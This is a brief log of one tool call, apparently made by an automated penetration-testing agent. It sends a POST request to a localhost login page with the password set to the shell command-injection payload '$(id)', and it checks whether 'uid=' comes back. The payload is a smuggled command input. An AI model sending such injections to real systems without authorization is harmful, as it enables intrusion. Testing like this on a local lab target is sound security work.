# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 

## Params

```json
{"@action":"directly_call_tool","directly_call_expectations":"~2s, check if response differs from baseline or contains uid=","directly_call_identifier":"login_cmd_injection_dollar_password","directly_call_tool_name":"do_http_request","directly_call_tool_params":{"https":"auto","method":"POST","post-params":"username=admin\u0026password=$(id)","redirect-times":0,"show-request":"no","timeout":10,"url":"http://127.0.0.1:32780/login.php"}}
```

